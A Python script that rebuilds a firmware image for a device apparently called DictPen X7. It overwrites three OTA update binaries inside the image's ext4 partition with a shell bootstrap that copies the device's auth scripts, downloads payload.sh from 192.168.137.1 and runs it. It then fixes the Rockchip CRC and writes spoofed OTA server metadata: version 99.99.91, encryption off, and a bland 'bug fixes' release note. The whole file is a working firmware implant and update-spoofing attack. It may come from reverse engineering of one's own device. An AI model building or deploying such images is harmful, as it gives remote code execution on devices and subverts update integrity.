import hashlib
import json
import os
import struct
import zipfile

from inspect_ext4 import Ext4

ZIP_PATH = r"<HOME>\Downloads\DictPen_X7_work_20261113.zip"
SRC_MEMBER = "./fw_4.8.6.img"
OUT_DIR = r"<HOME>\WorkBuddy\2026-11-13-20-44-09\dictpen_analysis"
OUTPUT = os.path.join(OUT_DIR, "fw_4.8.6_diag2.img")
METADATA_OUTPUT = os.path.join(OUT_DIR, "ota_diag2.json")
PAYLOAD = os.path.join(OUT_DIR, "payload.sh")

IMAGE_SIZE = 236964426
RKAF_BASE = 363046
CRC_OFFSET = IMAGE_SIZE - 36
INSTALL_OFFSET = 733734
INSTALL_SIZE = 6291456
CHUNK = 8 * 1024 * 1024

SEGMENT = 50 * 1024 * 1024


def make_crc_table():
    table = []
    for i in range(256):
        value = i << 24
        for _ in range(8):
            value = ((value << 1) ^ 0x04C10DB7) & 0xFFFFFFFF if value & 0x80000000 else (value << 1) & 0xFFFFFFFF
        table.append(value)
    return table


CRC_TABLE = make_crc_table()


def rk_crc32(crc, data):
    for value in data:
        crc = ((crc << 8) & 0xFFFFFFFF) ^ CRC_TABLE[((crc >> 24) ^ value) & 0xFF]
    return crc


def crc_file_region(path, start, end):
    crc = 0
    with open(path, "rb") as stream:
        stream.seek(start)
        remaining = end - start
        while remaining:
            data = stream.read(min(CHUNK, remaining))
            if not data:
                raise RuntimeError("EOF in CRC region")
            remaining -= len(data)
            crc = rk_crc32(crc, data)
    return crc


def extract_original():
    if os.path.exists(OUTPUT):
        os.remove(OUTPUT)
    with zipfile.ZipFile(ZIP_PATH) as archive, archive.open(SRC_MEMBER) as source, open(OUTPUT, "wb") as target:
        remaining = IMAGE_SIZE
        while remaining:
            data = source.read(min(CHUNK, remaining))
            if not data:
                raise RuntimeError("EOF in zip member")
            target.write(data)
            remaining -= len(data)
    actual = os.path.getsize(OUTPUT)
    if actual != IMAGE_SIZE:
        raise RuntimeError("bad size %d" % actual)


def verify_original_crc():
    crc = crc_file_region(OUTPUT, RKAF_BASE, CRC_OFFSET)
    with open(OUTPUT, "rb") as stream:
        stream.seek(CRC_OFFSET)
        embedded = struct.unpack("<I", stream.read(4))[0]
    print("original_rkcrc=%08x embedded=%08x match=%s" % (crc, embedded, crc == embedded))
    return crc == embedded


def inode_offset(fs, number):
    group = (number - 1) // fs.inodes_per_group
    index = (number - 1) % fs.inodes_per_group
    desc = fs.gdt_offset + group * fs.desc_size
    table = fs.u32(fs.data, desc + 8)
    if fs.desc_size >= 64:
        table |= fs.u32(fs.data, desc + 40) << 32
    return table * fs.block_size + index * fs.inode_size


def patch_file(fs, data, path, content, new_size=None):
    inode = fs.find(path)
    number = inode["number"]
    size = inode["size"] if new_size is None else new_size
    if len(content) > inode["size"] and new_size is None:
        raise RuntimeError("%s: content larger than file (%d > %d)" % (path, len(content), inode["size"]))
    blocks = fs.block_map(inode)
    if 0 not in blocks:
        raise RuntimeError("%s: no block 0" % path)
    physical = blocks[0]
    begin = physical * fs.block_size
    data[begin:begin + len(content)] = content
    # zero rest of first block to avoid ELF remnants confusing anything
    end = begin + fs.block_size
    data[begin + len(content):end] = b"\x00" * (end - begin - len(content))
    # update i_size (lo at +4, hi at +108)
    off = inode_offset(fs, number)
    struct.pack_into("<I", data, off + 4, size & 0xFFFFFFFF)
    struct.pack_into("<I", data, off + 108, (size >> 32) & 0xFFFFFFFF)
    print("patched %-24s inode=%d block=%d size=%d -> %d" % (path, number, physical, inode["size"], size))
    return number


def build_bootstrap(tag):
    body = (
        "#!/bin/sh\n"
        "mkdir -p /userdisk/diag\n"
        "{ echo %s:$1:$2;cat /usr/bin/*auth*.sh; }>/userdisk/diag/%s.txt 2>&1\n"
        "i=0\n"
        "while [ $i -lt 40 ]; do\n"
        "wget -qO /tmp/p.sh http://192.168.137.1/payload.sh&&break\n"
        "i=$((i+1));sleep 2\n"
        "done\n"
        "sh /tmp/p.sh %s\n"
        "exit 1\n"
    ) % (tag, tag, tag)
    if len(body) > 235:
        raise RuntimeError("bootstrap %s too big: %d" % (tag, len(body)))
    pad = 235 - len(body)
    body = body + "#" * (pad - 1) + "\n"
    assert len(body) == 235, len(body)
    return body.encode("ascii")


def patch_install_img():
    # load install.img region from the (original) output image
    with open(OUTPUT, "rb") as stream:
        stream.seek(INSTALL_OFFSET)
        img = bytearray(stream.read(INSTALL_SIZE))
    fs = Ext4.__new__(Ext4)
    fs.data = bytes(img)
    sb = fs.data[1024:2048]
    fs.blocks_count = fs.u32(sb, 4)
    fs.first_data_block = fs.u32(sb, 20)
    fs.block_size = 1024 << fs.u32(sb, 24)
    fs.blocks_per_group = fs.u32(sb, 32)
    fs.inodes_per_group = fs.u32(sb, 40)
    fs.inode_size = fs.u16(sb, 88)
    fs.feature_incompat = fs.u32(sb, 96)
    fs.desc_size = fs.u16(sb, 254) if fs.feature_incompat & 0x80 else 32
    fs.desc_size = max(32, fs.desc_size)
    if fs.u32(sb, 336):
        fs.blocks_count |= fs.u32(sb, 336) << 32
    fs.group_count = (fs.blocks_count - fs.first_data_block + fs.blocks_per_group - 1) // fs.blocks_per_group
    fs.gdt_offset = (fs.first_data_block + 1) * fs.block_size
    print("install.img: block_size=%d" % fs.block_size)

    data = bytearray(img)
    patch_file(fs, data, "/ydupdate_ab_ota.sh", build_bootstrap("S"))
    patch_file(fs, data, "/update_engine", build_bootstrap("E"))
    patch_file(fs, data, "/ota_download", build_bootstrap("D"))

    with open(OUTPUT, "r+b") as stream:
        stream.seek(INSTALL_OFFSET)
        stream.write(bytes(data))
    print("install.img rewritten (%d bytes)" % len(data))


def update_crc():
    crc = crc_file_region(OUTPUT, RKAF_BASE, CRC_OFFSET)
    with open(OUTPUT, "r+b") as stream:
        stream.seek(CRC_OFFSET)
        stream.write(struct.pack("<I", crc))
    print("patched_rkcrc=%08x" % crc)


def hashes_and_metadata():
    segments = []
    pos = 0
    num = 0
    while pos < IMAGE_SIZE:
        end = min(pos + SEGMENT, IMAGE_SIZE)
        segments.append({"num": num, "startpos": pos, "endpos": end, "md5": ""})
        pos = end
        num += 1
    whole_md5 = hashlib.md5()
    whole_sha256 = hashlib.sha256()
    with open(OUTPUT, "rb") as stream:
        for segment in segments:
            start = segment["startpos"]
            end = segment["endpos"]
            stream.seek(start)
            digest = hashlib.md5()
            remaining = end - start
            while remaining:
                data = stream.read(min(CHUNK, remaining))
                if not data:
                    raise RuntimeError("EOF while hashing")
                remaining -= len(data)
                digest.update(data)
                whole_md5.update(data)
                whole_sha256.update(data)
            segment["md5"] = digest.hexdigest()
    url = "http://192.168.137.1:14514/" + os.path.basename(OUTPUT)
    metadata = {
        "status": 1000,
        "msg": "success",
        "data": {
            "releaseNotes": {
                "publishDate": "2026-11-14",
                "version": "99.99.91",
                "content": "[{\"country\":\"zh_CN\",\"content\":\"1.优化系统.修复错误\"}]",
            },
            "sha256": whole_sha256.hexdigest(),
            "safe": {"encKey": None, "isEncrypt": 0},
            "version": {
                "segmentMd5": json.dumps(segments, separators=(",", ":")),
                "bakUrl": url,
                "versionAlias": "",
                "deltaUrl": url,
                "deltaID": 35242276,
                "fileSize": IMAGE_SIZE,
                "md5sum": whole_md5.hexdigest(),
                "versionName": "99.99.91",
                "sha": whole_sha256.hexdigest(),
            },
            "policy": {},
        },
    }
    with open(METADATA_OUTPUT, "w", encoding="utf-8") as stream:
        json.dump(metadata, stream, ensure_ascii=False, indent=2)
    print("segments=%d full_md5=%s" % (len(segments), whole_md5.hexdigest()))
    print("full_sha256=%s" % whole_sha256.hexdigest())


if __name__ == "__main__":
    extract_original()
    ok = verify_original_crc()
    patch_install_img()
    if ok:
        update_crc()
    hashes_and_metadata()
    print("output=%s size=%d" % (OUTPUT, os.path.getsize(OUTPUT)))
